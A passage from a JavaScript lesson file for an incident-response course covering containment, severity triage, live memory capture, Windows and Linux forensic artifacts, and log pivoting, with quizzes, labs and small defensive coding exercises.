              do: 'Pull the cable and watch the lights',
              see: 'The link light goes dark and the traffic to 198.51.100.7 stops. The two other machines on the list show no new connections. You write the time in your log.',
            },
            {
              do: 'Check the other two machines',
              ask: 'Both machines had talked to the server. What do you do?',
              replies: ['Assume they are fine', 'Examine them for the same signs, and isolate them if they show any', 'Reboot them'],
              right: 1,
              why: 'Anything the infected host reached may be infected too. Check each for the same indicators before you call the incident contained.',
            },
          ],
          record: 'In your own words: why is keeping the machine powered on part of good containment?',
          after: 'Contained does not mean over. It means the harm stopped growing.',
        },
      },
      {
        say: 'Eradication removes the attacker’s way in: malware, back doors, rogue accounts, and the hole they came through. Miss one and they walk back in.',
        board: {
          title: 'Eradicate, then recover',
          lines: [
            'Eradicate: remove malware, extra accounts, back doors',
            'Fix the hole: patch, close the port, add MFA',
            'Recover: rebuild or restore from a known-good backup',
            'Reset passwords after you know the full scope',
            'Return in stages, and watch closely',
          ],
        },
      },
      { say: 'For a badly compromised machine, the safe answer is to rebuild it from a clean image, not to clean it. You cannot be sure you found everything.' },
      {
        check: {
          ask: 'A ransomware attack hit a server. Backups from two days ago exist and test clean. What is the safest recovery step?',
          replies: ['Pay the attacker and use their decryption tool', 'Rebuild the server and restore from the clean backup, after closing the hole', 'Restore from backup straight away onto the same infected machine', 'Delete the backups to be safe'],
          right: 1,
          why: 'Restore onto a clean rebuilt machine, and close how they got in, or it happens again. Payment is no guarantee of data back, so it is a business and legal decision, not step one.',
        },
      },
      { say: 'Tell people what you know, plainly, and what you do not know yet. Update them on a schedule. Silence breeds rumor.' },
      { say: 'After recovery, keep watching closely for a few weeks. Attackers often come back through a door you missed.' },
      { say: 'In the U.S., tell your lawyer early and ask about reporting to law enforcement. The FBI’s IC3 takes cybercrime reports.' },
      {
        say: 'Last, the report. An executive wants impact and cost. An engineer wants the timeline and the root cause. Write for both.',
        board: {
          title: 'An incident report',
          lines: [
            'Summary: what happened, in plain words',
            'Timeline: key events, in UTC',
            'Impact: systems, data, people, cost',
            'Root cause: how they got in; why we missed it',
            'Actions taken, and what we will change',
          ],
        },
      },
      {
        check: {
          ask: 'Which sentence belongs in an executive summary?',
          replies: ['The attacker used a Bash reverse shell with a two-stage payload', 'An attacker guessed one password and reached one server. No data was taken; it is fixed', 'Dave should have used a better password'],
          right: 1,
          why: 'A manager needs what happened, the impact and the state now, in plain words. Technical detail belongs in a later section, and blame has no place.',
        },
      },
      { say: 'Hold a lessons-learned meeting within a couple of weeks, while memories are fresh. Keep it blameless: ask what let it happen, not who failed.' },
      {
        code: {
          title: 'Write the executive summary',
          kind: 'write',
          prompt: 'Using the facts below, write a short incident summary for the company’s manager, in plain words. Facts: On March 14 at 02:44 UTC an attacker logged in to the file server by guessing the admin password after 15 failed tries. They created an account named support2 and downloaded one script. The logs show no data taken. At 03:05 the server was disconnected from the network. The password was changed, the account removed, and two-factor sign-in was turned on.',
          starter: 'Some guy hacked us because Dave was careless with the password. It was a bad night. We fixed it.',
          tests: [
            { name: 'Between 45 and 110 words', words: [45, 110] },
            { name: 'Says when it happened (March 14 or 02:44)', uses: 'march 14|02:44', flags: 'i' },
            { name: 'Names the account support2', uses: 'support2' },
            { name: 'Says the server was disconnected, isolated or contained', uses: 'disconnect|isolat|contain|unplug|offline|cut off', flags: 'i' },
            { name: 'Says what was changed (password or two-factor)', uses: 'password|two-factor|2fa|mfa', flags: 'i' },
            { name: 'No blame words', lacks: '\\b(careless|lazy|stupid|negligent|fault)\\b', flags: 'i' },
          ],
          hints: [
            'Open with what happened and when: the date, the time, and the server.',
            'Then say how they got in, what they did, what the logs show was taken, how you stopped it, and what you changed.',
          ],
          solution: 'On March 14 at 02:44 UTC an attacker logged in to the file server after guessing the admin password in 15 tries. They created an account named support2 and downloaded one script. The logs show no data was taken. At 03:05 we disconnected the server from the network. We changed the password, removed the account and turned on two-factor sign-in.',
          review: 'Plain words, what and when first, the facts only, what was stopped and what changed, and no blame on any person.',
          after: 'Short, factual and blameless. A manager can act on that.',
        },
      },
      { note: { prompt: 'Write one thing you would change in your own life or workplace after this class.', example: 'Turn on two-factor sign-in for my email today.' } },
      { pause: PAUSE },
    ],
    recap: [
      'Containment stops the spread without destroying evidence: block, disable, isolate or unplug, and keep the machine on.',
      'Eradication removes the attacker’s access and fixes the hole; recovery rebuilds or restores from a clean backup, in stages.',
      'A report has a summary, a UTC timeline, the impact, the root cause and what changes.',
      'A lessons-learned review is blameless: what let it happen, not who failed.',
    ],
    words: [
      { term: 'containment', means: 'actions that stop an incident from spreading or doing more harm' },
      { term: 'eradication', means: 'removing the attacker’s malware, accounts and ways back in' },
      { term: 'recovery', means: 'returning systems to normal service from a clean state' },
      { term: 'root cause', means: 'the underlying reason the incident was possible' },
      { term: 'lessons learned', means: 'the review after an incident that finds what to change' },
      { term: 'blameless review', means: 'a review that asks what failed in the process, not who to punish' },
    ],
    homework: {
      deed: 'Write a one-page incident report on a real breach in the news',
      how: 'Pick a publicly reported breach. In a document, write the five report parts: a plain summary, a short timeline, the impact, the likely root cause, and three changes that would have helped. Use only what the public reports say, and mark anything you are guessing.',
    },
  },

  // ═════════════════════════════════════════════ Unit 2 · Practice (5–8)

  // ───────────────────────────────────────────────────────────── Lesson 5
  {
    id: 'cyb302-5',
    title: 'Triage in Practice: Severity, Scope and Spread',
    minutes: 13,
    goals: [
      'Rate realistic incidents with a severity matrix, and give the reason for each rating',
      'Keep scoping as you learn: accounts, hosts, data and the true start time',
      'Catch the three triage mistakes: rating by noise, stopping at one host, closing too soon',
    ],
    steps: [
      {
        say: 'Unit 2 begins. You know the lifecycle. Now we practice triage on messy, realistic alerts until rating them is second nature.',
        board: {
          title: 'CYB 302 · Lesson 5: Triage in practice',
          lines: [
            'A severity matrix you can defend',
            'Scope: how far has it spread?',
            'Three mistakes triage teams make',
            'Practice: rate four real-style cases',
          ],
        },
      },
      {
        say: 'Most teams use a simple matrix. One side is impact: what it touches. The other is urgency: is it still active and spreading?',
        board: {
          title: 'A severity matrix',
          lines: [
            'Critical: active and spreading, or key data leaving',
            'High: confirmed compromise, held to a few hosts',
            'Medium: suspicious, unconfirmed, limited reach',
            'Low: blocked or harmless; log it and watch',
          ],
        },
      },
      { say: 'Severity sets the clock. A critical incident wakes people at night; a low one waits for Monday. The plan agrees these rules in advance.' },
      { say: 'A worked example. An alert says a user’s laptop ran PowerShell that downloaded a file from an unknown site. What do you ask first?' },
      { say: 'Is it one laptop or many? Did the file run? Has the laptop reached out to anything since? Those answers move it between medium and critical.' },
      {
        check: {
          ask: 'The same suspicious PowerShell command shows up on 30 laptops within ten minutes. How does that change the rating?',
          replies: ['It stays medium; it is the same alert', 'It rises: spread across many hosts points to critical', 'It falls: so many hosts means a false alarm'],
          right: 1,
          why: 'Spread is half of severity. One host is a case; thirty in ten minutes is an outbreak, perhaps through a shared login or a worm. Escalate and contain fast.',
        },
      },
      {
        say: 'Scope is the question that never stops. Each fact is a thread to pull: one stolen login may have been used on other machines too.',
        board: {
          title: 'Scoping questions',
          lines: [
            'Which accounts were used?',
            'Which hosts did those accounts touch?',
            'Which data could those hosts reach?',
            'When did it start? (often well before the alert)',
          ],
        },
      },
      { say: 'Now the mistakes. First, rating by noise. The alert with the most hits is often a scanner bouncing off the firewall, which is harmless.' },
      { say: 'Second, stopping at the first machine. Attackers move. Clean one host and miss the second, and they are back by morning.' },
      { say: 'Third, closing too soon. "We removed the malware" is not "we know how they got in". Without the cause, the door stays open.' },
      {
        lab: {
          title: 'Rate four cases at the watch wall',
          at: 2,
          intro: 'Back to the watch wall. Zeke has four cases from last week. Rate each one, then compare your rating with what the team decided.',
          steps: [
            {
              do: 'Case A: a USB stick with malware, caught on insert',
              see: 'Antivirus blocked the file before it ran. One machine, no outbound traffic after. The team rated it low: logged, and the user reminded about found USB sticks.',
            },
            {
              do: 'Case B: a payroll login from two countries',
              see: 'The account signed in from Ohio, then from overseas 50 minutes later, and changed the direct-deposit bank account. The team rated it high and locked the account.',
            },
            {
              do: 'Case C: a web server at 100% CPU',
              ask: 'The process is a cryptominer, and the server holds no customer data. How do you rate it?',
              replies: ['Low: no data is at risk', 'High: a confirmed compromise, even without data', 'Ignore it: CPU spikes are normal'],
              right: 1,
              why: 'Someone ran code on your server. That is a confirmed compromise, and the same door could let in worse. Rate it high, contain it, and find how they got in.',
            },
            {
              do: 'Case D: forty hosts calling one address',
              ask: 'Forty machines contact the same unknown address every 60 seconds. What rating?',
              replies: ['Medium', 'Critical', 'Low'],
              right: 1,
              why: 'Regular check-ins from many hosts look like command and control: malware waiting for orders. Widespread and active means critical.',
            },
          ],
          record: 'In your own words: why did the cryptominer rate high even though no data was at risk?',
          after: 'None of these was rated by how loud it was. Reach and activity decided every one.',
        },
      },
      {
        say: 'Teams also track a few numbers. Dwell time is how long the attacker was inside before anyone noticed. Shorter is better.',
        board: {
          title: 'Numbers responders track',
          lines: [
            'Dwell time: first intrusion → detection',
            'Time to contain: detection → containment',
            'Time to recover: containment → normal service',
          ],
        },
      },
      {
        solve: {
          title: 'Dwell time',
          prompt: 'The first malicious login was on March 2 at 14:00 UTC. The alert fired on March 9 at 08:00 UTC. How many hours was the attacker inside before detection?',
          answer: 162,
          unit: 'hours',
          hints: [
            'Count from March 2 14:00 to March 9 14:00 first.',
            'That is 7 days, or 168 hours. The alert came 6 hours before 14:00.',
          ],
          solution: 'March 2 14:00 to March 9 14:00 is 7 × 24 = 168 hours. The alert came at 08:00, six hours sooner: 168 − 6 = 162 hours.',
          after: 'Almost a week. Real dwell times are often longer, which is why logs are kept for months, not days.',
        },
      },
      {
        check: {
          ask: 'You remove malware from a server and the alerts stop. A manager asks if the incident is closed. What do you say?',
          replies: ['Yes, the alerts stopped', 'Yes, once we reboot it', 'Not yet: we still need the way in and whether other hosts are affected'],
          right: 2,
          why: 'Quiet alerts mean the symptom stopped, not that the attacker left. Until you know how they got in and have checked the scope, the incident stays open.',
        },
      },
      { say: 'Severity can change. Re-rate each time you learn something, and tell the team when it moves up or down.' },
      { say: 'Write each rating with its reason. "High, because a confirmed login changed payroll data" can be checked. "High, it felt bad" cannot.' },
      {
        explain: {
          ask: 'In your own words: what two things decide an incident’s severity, and why is the loudest alert not always the worst?',
          look: ['impact', 'spread', 'active', 'data'],
          model: 'Severity depends on impact, meaning what systems and data it touches, and urgency, meaning whether it is active and spreading. A noisy alert, like a blocked scan, may touch nothing, while a quiet login can change payroll.',
        },
      },
      { pause: PAUSE },
    ],
    recap: [
      'Rate severity by impact (what it touches) and urgency (is it active and spreading), and write the reason beside the rating.',
      'Scoping never stops: accounts, the hosts they touched, the data reachable, and the true start time.',
      'Avoid rating by noise, stopping at one host, and closing before you know the way in.',
      'Dwell time, time to contain and time to recover show how fast a team really is.',
    ],
    words: [
      { term: 'severity', means: 'how serious an incident is, from its impact and how fast it is spreading' },
      { term: 'scope', means: 'everything an incident has touched: accounts, hosts, data and time span' },
      { term: 'dwell time', means: 'how long an attacker was inside before being detected' },
      { term: 'command and control', means: 'the channel malware uses to check in with an attacker for orders' },
      { term: 'beaconing', means: 'regular, repeated check-ins from infected machines to one address' },
      { term: 'escalation', means: 'raising an incident’s rating and calling in more people' },
    ],
    homework: {
      deed: 'Rate five real security incidents with a severity matrix',
      how: '1. Copy the four-row severity matrix onto a page. 2. Find five incidents: alerts on your own accounts (the security pages of your email account), or five breach stories in the news. 3. For each, write what it touched, whether it was still active, a rating, and one sentence giving the reason. 4. Circle the one you would handle first and say why.',
    },
  },

  // ───────────────────────────────────────────────────────────── Lesson 6
  {
    id: 'cyb302-6',
    title: 'Live Response: Collecting Memory and Volatile Data',
    minutes: 13,
    goals: [
      'Collect volatile data from a running machine in the right order, with trusted tools',
      'Name the free tools that capture and read memory',
      'Avoid the slips that spoil a capture or hand an attacker your keys',
    ],
    steps: [
      {
        say: 'Lesson 2 said memory goes first. Today you practice how: the tools, the order, and the slips that spoil a capture.',
        board: {
          title: 'CYB 302 · Lesson 6: Live response',
          lines: [
            'Capture memory before anything else',
            'Run trusted tools from your own USB',
            'Save output to your drive, not theirs',
            'Hash and log every file you collect',
          ],
        },
      },
      {
        say: 'What vanishes at power-off is worth collecting while the machine runs. Here is the list, roughly in order.',
        board: {
          title: 'Volatile data to collect',
          lines: [
            'A memory image (all of RAM)',
            'Running processes and their command lines',
            'Network connections and listening ports',
            'Logged-on users, scheduled tasks, services',
          ],
        },
      },
      { say: 'Capture tools are free. FTK Imager, Magnet RAM Capture and WinPmem on Windows; LiME and AVML on Linux.' },
      {
        say: 'Then Volatility 3, a free open-source framework, reads the capture. It shows processes and connections as they were at that moment.',
        board: {
          title: 'Reading memory with Volatility 3',
          lines: [
            'windows.pslist: the running processes',
            'windows.pstree: which process started which',
            'windows.netscan: network connections',
            'windows.cmdline: each process’s command line',
          ],
        },
      },
      { say: 'Watch the parent of each process. A Word document that starts PowerShell is a classic sign of a malicious attachment.' },
      { say: 'Volatility only reads; it never changes the capture. You can run it again and again on a copy while the original sits sealed.' },
      { say: 'Run every tool from your own clean USB drive. A program on the suspect machine may have been swapped for the attacker’s version, which lies.' },
      { say: 'Save the output to your external drive, never the suspect’s disk. Writing there could overwrite deleted files you need.' },
      {
        check: {
          ask: 'Where should a memory capture be saved?',
          replies: ['To the suspect machine’s desktop', 'To a clean external drive you brought', 'To a shared folder on the compromised network'],
          right: 1,
          why: 'Writing to the suspect disk can overwrite deleted evidence, and the compromised network may be watched. Your own clean drive keeps the capture safe and the disk untouched.',
        },
      },
      {
        say: 'Every action you take changes the machine a little. So take the fewest steps, and write each one down.',
        board: {
          title: 'Every action changes the machine',
          lines: [
            'Your tool uses memory and leaves traces',
            'So: fewest steps, smallest tools',
            'Write down each command and the time',
            'Then you can explain every change',
          ],
        },
      },
      {
        lab: {
          title: 'Capture memory at the network bench',
          at: 1,
          intro: 'Over to the network bench. Anneke has a live laptop, cut off from the network and still running. Let’s collect what will vanish.',
          steps: [
            {
              do: 'Plug in your response USB',
              see: 'Your drive holds the capture tool and an empty output folder. You note the time, 10:42 UTC. The laptop shows your drive as E:.',
            },
            {
              do: 'Run the memory capture to E:',
              see: 'The tool writes a 16 GB file to your drive in about three minutes. You note the start and end times on the form.',
            },
            {
              do: 'Hash the capture',
              see: 'The SHA-256 of the memory file goes on the form, beside the file name, the laptop’s serial number and your initials.',
            },
            {
              do: 'Decide what comes next',
              ask: 'Memory is captured. The laptop’s disk is encrypted with BitLocker. What do you do before any power-off?',
              replies: ['Nothing; just pull the plug', 'Get the recovery key from IT, or image the disk while it is unlocked', 'Turn BitLocker off'],
              right: 1,
              why: 'Powered off, an encrypted disk cannot be read without its key. Get the recovery key from IT records, or image the disk while it runs. Never change its settings.',
            },
          ],
          record: 'In your own words: why did you write the times and the hash down right away?',
          after: 'Clean, in order, and written down. That capture will hold up.',
        },
      },
      {
        solve: {
          title: 'How big a drive do you bring?',
          prompt: 'You must capture memory from three laptops with 16 GB, 16 GB and 32 GB of RAM, and keep a second copy of each capture. At least how many GB of space do you need?',
          answer: 128,
          unit: 'GB',
          hints: [
            'Add up the RAM first.',
            'That is 64 GB of captures. Now double it for the second copies.',
          ],
          solution: '16 + 16 + 32 = 64 GB of captures. Two copies of each: 64 × 2 = 128 GB. Bring more than that: a 256 GB drive leaves room for logs and tool output.',
          after: 'Always pack more space than the sum. Running out mid-capture is a bad moment.',
        },
      },
      { say: 'Common slips: running antivirus first, which can delete the very file you need, and rebooting "to see if it helps".' },
      { say: 'Never type a domain admin password on a suspect machine. If a password stealer is running there, you just handed over the keys to everything.' },
      {
        check: {
          ask: 'Why should you avoid signing in with a domain admin account on a compromised machine?',
          replies: ['It is slower', 'Admins cannot run forensic tools', 'A credential stealer there could capture the admin password'],
          right: 2,
          why: 'Malware on the machine may read passwords from memory or the keyboard. Use a limited account made for response work, and change it afterward.',
        },
      },
      { say: 'Cloud servers are different. You can snapshot a virtual machine’s disk from the cloud console without logging in to it at all.' },
      {
        note: {
          prompt: 'Write your live response order for a running Windows laptop, as numbered steps.',
          example: '1 note the time 2 cut the network 3 memory to my USB 4 hash it 5 processes and connections 6 decide on power-off',
        },
      },
      { pause: PAUSE },
    ],
    recap: [
      'Collect what vanishes first: memory, then processes, connections, users and tasks.',
      'Run tools from your own clean USB and save to it. Never write to the suspect’s disk.',
      'Volatility 3 reads a memory capture: processes, their parents, connections and command lines.',
      'Never sign in as a domain admin on a suspect machine, and do not run antivirus or reboot first.',
    ],
    words: [
      { term: 'live response', means: 'collecting evidence from a machine while it is still running' },
      { term: 'memory image', means: 'a copy of everything in a computer’s RAM at one moment' },
      { term: 'Volatility 3', means: 'a free, open-source framework for reading memory images' },
      { term: 'parent process', means: 'the program that started another program' },
      { term: 'credential stealer', means: 'malware that captures passwords from memory or the keyboard' },
      { term: 'snapshot', means: 'a point-in-time copy of a virtual machine’s disk, taken from the cloud console' },
    ],
    homework: {
      deed: 'List the running processes and connections on your own computer',
      how: 'On your own computer only. Windows: open Task Manager, then Details; in PowerShell run netstat -ano. Mac: open Activity Monitor; in Terminal run lsof -i. 1. Note the time. 2. Write down ten processes and what each one is (look up any you do not know). 3. Save the netstat or lsof output to a file. 4. Hash that file (Windows: Get-FileHash; Mac: shasum -a 256) and write the hash beside it.',
    },
  },

  // ───────────────────────────────────────────────────────────── Lesson 7
  {
    id: 'cyb302-7',
    title: 'Windows and Linux Artifacts: Where the Story Hides',
    minutes: 13,
    goals: [
      'Read logon types and the Windows events that show privilege, services and process starts',
      'Find traces of programs that ran even after the files are deleted',
      'Check a Linux server’s logins, history, scheduled jobs and SSH keys',
    ],
    steps: [
      {
        say: 'In lesson 3 you met 4624, 4625, 4720 and 1102. Today we go deeper, into the places a disk remembers what happened after the attacker tries to hide it.',
        board: {
          title: 'CYB 302 · Lesson 7: Artifacts',
          lines: [
            'Logon types and more Windows events',
            'Traces of programs that ran',
            'Linux: history, cron and SSH keys',
            'Practice: who guessed their way in?',
          ],
        },
      },
      {
        say: 'An artifact is any trace a system leaves as a side effect of use. Attackers clean up what they know about. They rarely know about all of these.',
        board: {
          title: 'More Windows Event IDs',
          lines: [
            '4624 logon type: 2 keyboard · 3 network · 10 Remote Desktop',
            '4672: special (admin) privileges given at logon',
            '4688: a new process started (if auditing is on)',
            '7045 (System log): a new service installed',
          ],
        },
      },
      { say: 'Logon type tells you how someone came in. A type 10 logon at 3 a.m. on a file server means someone used Remote Desktop, from somewhere.' },
      { say: 'Attackers often install a service so their tool restarts with the machine. That is persistence, and 7045 is where it shows.' },
      {
        check: {
          ask: 'A 4624 on a file server shows logon type 10 at 03:04, followed by 7045. What happened?',
          replies: ['Someone came in over Remote Desktop and then installed a service', 'A user typed at the keyboard and logged off', 'The audit log was cleared'],
          right: 0,
          why: 'Type 10 is Remote Desktop, and 7045 in the System log is a new service. Together they suggest someone logged in remotely and set up a way to stay.',
        },
      },
      {
        say: 'Programs leave traces too. Even when the tool is deleted, Windows often remembers that it ran.',
        board: {
          title: 'Traces of programs that ran (Windows)',
          lines: [
            'Prefetch: programs run, with times (on workstations)',
            'Amcache: programs seen on the system, with hashes',
            'LNK files and jump lists: files that were opened',
            'Browser history: downloads and sites visited',
          ],
        },
      },
      { say: 'Prefetch is off by default on Windows Server, so on servers lean on the event logs and Amcache instead.' },
      {
        say: 'On Linux, the trail lives in a handful of files you should check on every server you investigate.',
        board: {
          title: 'Linux traces',
          lines: [
            '/var/log/auth.log or /var/log/secure: logins, sudo',
            '~/.bash_history: commands typed',
            'crontab and /etc/cron.*: scheduled jobs',
            '~/.ssh/authorized_keys: keys allowed to log in',
          ],
        },
      },
      { say: 'Check authorized_keys every time. An attacker who adds a key there can log in again without any password at all.' },
      {
        check: {
          ask: 'An attacker’s SSH key is in a server’s authorized_keys file. You change the account’s password. Is the attacker locked out?',
          replies: ['Yes, the password is new', 'Yes, after a reboot', 'No: key logins skip the password, so remove the key too'],
          right: 2,
          why: 'A key login proves who you are with the private key, not the password. Remove unknown keys, check every account’s authorized_keys, and look at cron for a job that adds it back.',
        },
      },
      { say: 'Bash history is easy to erase. An empty history file for a busy admin is itself a clue, like the 1102 in Windows.' },
      { say: 'A cron job that runs every minute and fetches a script from the internet is a classic way to come back. Read every crontab line.' },
      { say: 'Collect the artifacts from the image, not the live system, and note which tool parsed each one. Tools differ, and you may need to say which.' },
      { say: 'On your slate now: turn a pile of logon events into the one fact that matters, which address guessed its way in.' },
      {
        code: {
          title: 'Who guessed their way in?',
          kind: 'js',
          prompt: 'Each event is `{ id, ip, user }`, with `id` a Windows Event ID: `4625` a failed logon, `4624` a successful one.\n\nWrite `failedByIp(events)`: an object counting the `4625` events of each address, like `{ \'203.0.113.7\': 4 }`. An address with no failures is not in it.\n\nThen write `guessedIn(events, limit)`: an ARRAY of the addresses with at least `limit` failures that ALSO have a `4624` success, in the order of each one’s first failure.',
          starter: `const events = [
  { id: 4625, ip: '203.0.113.7', user: 'admin' },
  { id: 4625, ip: '203.0.113.7', user: 'admin' },
  { id: 4625, ip: '198.51.100.20', user: 'jsmith' },
  { id: 4625, ip: '203.0.113.7', user: 'admin' },
  { id: 4625, ip: '203.0.113.7', user: 'admin' },
  { id: 4624, ip: '198.51.100.20', user: 'jsmith' },
  { id: 4624, ip: '203.0.113.7', user: 'admin' },
  { id: 4720, ip: '203.0.113.7', user: 'support2' },
];

function failedByIp(events) {
  const counts = {};
  // add one to counts[ip] for each 4625

  return counts;
}

function guessedIn(events, limit) {
  // addresses with at least limit failures AND a 4624 success
  return [];
}

console.log(failedByIp(events));
console.log(guessedIn(events, 3));
`,
          tests: [
            { name: 'the failures are counted by address', run: 'failedByIp(events)', expect: { '203.0.113.7': 4, '198.51.100.20': 1 } },
            { name: 'with a limit of 3, only 203.0.113.7 guessed its way in', run: 'guessedIn(events, 3)', expect: ['203.0.113.7'] },
            { name: 'with a limit of 1, both did, in order of first failure', run: 'guessedIn(events, 1)', expect: ['203.0.113.7', '198.51.100.20'] },
            { name: 'failures with no success are not a way in', run: "guessedIn([{ id: 4625, ip: '203.0.113.9', user: 'a' }, { id: 4625, ip: '203.0.113.9', user: 'a' }], 2)", expect: [] },
            { name: 'no events, no counts', run: 'failedByIp([])', expect: {} },
            { name: 'a success alone is not counted as a failure', run: "failedByIp([{ id: 4624, ip: '198.51.100.5', user: 'b' }])", expect: {} },
          ],
          hints: [
            'In `failedByIp`, loop over the events and, for each `4625`, do `counts[e.ip] = (counts[e.ip] || 0) + 1`.',
            'The keys of an object keep the order they were added in, so `Object.keys(failedByIp(events))` lists the addresses in order of first failure.',
            '`return Object.keys(counts).filter((ip) => counts[ip] >= limit && events.some((e) => e.id === 4624 && e.ip === ip));` with `const counts = failedByIp(events);` before it.',
          ],
          solution: `const events = [
  { id: 4625, ip: '203.0.113.7', user: 'admin' },
  { id: 4625, ip: '203.0.113.7', user: 'admin' },
  { id: 4625, ip: '198.51.100.20', user: 'jsmith' },
  { id: 4625, ip: '203.0.113.7', user: 'admin' },
  { id: 4625, ip: '203.0.113.7', user: 'admin' },
  { id: 4624, ip: '198.51.100.20', user: 'jsmith' },
  { id: 4624, ip: '203.0.113.7', user: 'admin' },
  { id: 4720, ip: '203.0.113.7', user: 'support2' },
];

function failedByIp(events) {
  const counts = {};
  for (const e of events) {
    if (e.id === 4625) counts[e.ip] = (counts[e.ip] || 0) + 1;
  }
  return counts;
}

function guessedIn(events, limit) {
  const counts = failedByIp(events);
  return Object.keys(counts).filter(
    (ip) => counts[ip] >= limit && events.some((e) => e.id === 4624 && e.ip === ip),
  );
}

console.log(failedByIp(events));
console.log(guessedIn(events, 3));
`,
          after: 'That is a real detection rule in miniature. A SIEM runs the same logic over millions of events and raises an alert.',
        },
      },
      {
        note: {
          prompt: 'From memory, write the four new Windows events and the four Linux places to check, with one line each on what they show.',
          example: '4672 admin rights at logon · 7045 new service · authorized_keys: keys that can log in',
        },
      },
      { pause: PAUSE },
    ],
    recap: [
      'Logon type says how someone came in: 2 at the keyboard, 3 over the network, 10 by Remote Desktop.',
      '4672 marks admin rights at logon, 4688 a new process, 7045 a new service: a common way to stay.',
      'Prefetch, Amcache, LNK files and browser history remember programs and files even after deletion.',
      'On Linux check auth.log, bash history, every crontab and every authorized_keys file.',
    ],
    words: [
      { term: 'artifact', means: 'a trace a system leaves as a side effect of use, useful as evidence' },
      { term: 'logon type', means: 'the number in a Windows logon event that says how the user came in' },
      { term: 'persistence', means: 'a way an attacker keeps access across reboots and password changes' },
      { term: 'Prefetch', means: 'Windows files that record programs that ran, and when' },
      { term: 'Amcache', means: 'a Windows record of programs present on the system, with their hashes' },
      { term: 'authorized_keys', means: 'the Linux file listing the SSH keys allowed to log in to an account' },
      { term: 'crontab', means: 'a list of scheduled jobs a Linux system runs automatically' },
    ],
    homework: {
      deed: 'Find three artifacts on your own computer and write what each shows',
      how: 'On your own computer only. Windows: in Event Viewer, filter the Security log for 4624 and note the logon type of your last three; open C:\\Windows\\Prefetch and list five programs with dates. Mac or Linux: run last in Terminal, and run crontab -l. 1. Write each artifact, where you found it, and what it shows. 2. Mark which entries were you.',
    },
  },

  // ───────────────────────────────────────────────────────────── Lesson 8
  {
    id: 'cyb302-8',
    title: 'Timeline Practice: Pivots, Offsets and Proof',
    minutes: 13,
    goals: [
      'Pivot from one indicator to the next until the scope stops growing',
      'Find a machine’s clock offset from an event two machines both saw',
      'Tag timeline steps with MITRE ATT&CK, and give every row a source',
    ],
    steps: [
      {
        say: 'In lesson 3 you merged logs into a timeline. Real cases are messier: clues branch, clocks disagree, and some rows have no source at all.',
        board: {
          title: 'CYB 302 · Lesson 8: Timeline practice',
          lines: [
            'Pivot until nothing new turns up',
            'Find a clock’s offset from a shared event',
            'Tag the steps with MITRE ATT&CK',
            'Every row needs a source',
          ],
        },
      },
      {
        say: 'Pivoting is a loop. Search for what you know, collect what you find, and search again with it.',
        board: {
          title: 'The pivot loop',
          lines: [
            'Start with one indicator: an address, account or host',
            'Search every log for it',
            'Each hit gives new indicators',
            'Repeat until a pass finds nothing new',
          ],
        },
      },
      { say: 'A worked pivot. The firewall shows 203.0.113.7. The VPN log shows that address used the login mlee. The file server shows mlee opened payroll.' },
      { say: 'Now pivot on mlee. Which other machines did that account sign in to? Each answer widens the scope, or tells you it has stopped growing.' },
      {
        check: {
          ask: 'Your pivot on a stolen account finds it signed in to a second server you had not looked at. What next?',
          replies: ['Ignore it; it was not in the first alert', 'Add that server to the scope and collect its logs', 'Delete the account’s history'],
          right: 1,
          why: 'Anything the stolen account touched is in scope until proved clean. Collect the second server’s logs and pivot again from whatever you find there.',
        },
      },
      { say: 'On your slate: write the pivot loop. Given a pile of logon records, find everything connected to one bad address.' },
      {
        code: {
          title: 'Pivot until nothing new turns up',
          kind: 'js',
          prompt: 'Each record is `{ ip, account, host }`: an address used an account on a host. Two records are connected when they share any of the three values.\n\nWrite `pivot(records, start)`. Begin with the one indicator `start`. Any record holding a known indicator adds all three of its values to what you know. Keep going until a full pass adds nothing new, then return everything you know as an ARRAY, sorted (plain `.sort()`). `start` is always in the answer, even when nothing matches it.',
          starter: `const records = [
  { ip: '203.0.113.7', account: 'mlee', host: 'vpn' },
  { ip: '10.0.4.12', account: 'mlee', host: 'files01' },
  { ip: '10.0.4.12', account: 'svc-backup', host: 'files01' },
  { ip: '10.0.4.30', account: 'svc-backup', host: 'db02' },
  { ip: '10.0.9.5', account: 'akhan', host: 'print01' },
];

function pivot(records, start) {
  const known = new Set([start]);
  // pass over the records again and again until nothing new is added

  return [];
}

console.log(pivot(records, '203.0.113.7'));
`,
          tests: [
            { name: 'from the bad address, the whole connected group', run: "pivot(records, '203.0.113.7')", expect: ['10.0.4.12', '10.0.4.30', '203.0.113.7', 'db02', 'files01', 'mlee', 'svc-backup', 'vpn'] },
            { name: 'the unconnected printer group stays apart', run: "pivot(records, 'akhan')", expect: ['10.0.9.5', 'akhan', 'print01'] },
            { name: 'an indicator found nowhere is still returned', run: "pivot(records, 'nobody')", expect: ['nobody'] },
            { name: 'works when the records come in another order (it needs more passes)', run: "pivot(records.slice().reverse(), '203.0.113.7')", expect: ['10.0.4.12', '10.0.4.30', '203.0.113.7', 'db02', 'files01', 'mlee', 'svc-backup', 'vpn'] },
          ],
          hints: [
            'Use a flag: `let grew = true; while (grew) { grew = false; for (const r of records) { … } }`.',
            'For each record, `const vals = [r.ip, r.account, r.host];`. If `vals.some((v) => known.has(v))`, add each value not yet known and set `grew = true`.',
            'After the loop: `return [...known].sort();`.',
          ],
          solution: `const records = [
  { ip: '203.0.113.7', account: 'mlee', host: 'vpn' },
  { ip: '10.0.4.12', account: 'mlee', host: 'files01' },
  { ip: '10.0.4.12', account: 'svc-backup', host: 'files01' },
  { ip: '10.0.4.30', account: 'svc-backup', host: 'db02' },
  { ip: '10.0.9.5', account: 'akhan', host: 'print01' },
];

function pivot(records, start) {
  const known = new Set([start]);
  let grew = true;
  while (grew) {
    grew = false;
    for (const r of records) {
      const vals = [r.ip, r.account, r.host];
      if (vals.some((v) => known.has(v))) {
        for (const v of vals) {
          if (!known.has(v)) {
            known.add(v);
            grew = true;
          }
        }
      }
    }
  }
  return [...known].sort();
}

console.log(pivot(records, '203.0.113.7'));
`,
          after: 'From one address to a database server, through a service account nobody suspected. That is how scope really grows.',
        },
      },
      {
        say: 'Next, clocks. In lesson 3 you were told each clock’s error. On the job you must find it yourself.',
        board: {
          title: 'Finding a clock’s offset',
          lines: [
            'Find one event both machines logged',
            'Trust the machine synced to a time server',
            'Offset = trusted time − the other’s time',
            'Add the offset to every stamp from that machine',
          ],
        },
      },
      { say: 'A logon is ideal. The server logs it, and so does the domain controller that checked the password. Same event, two clocks.' },
      { say: 'Always trust the machine that syncs to a time server. Domain controllers usually do, and the rest of the domain takes its time from them.' },
      {
        solve: {
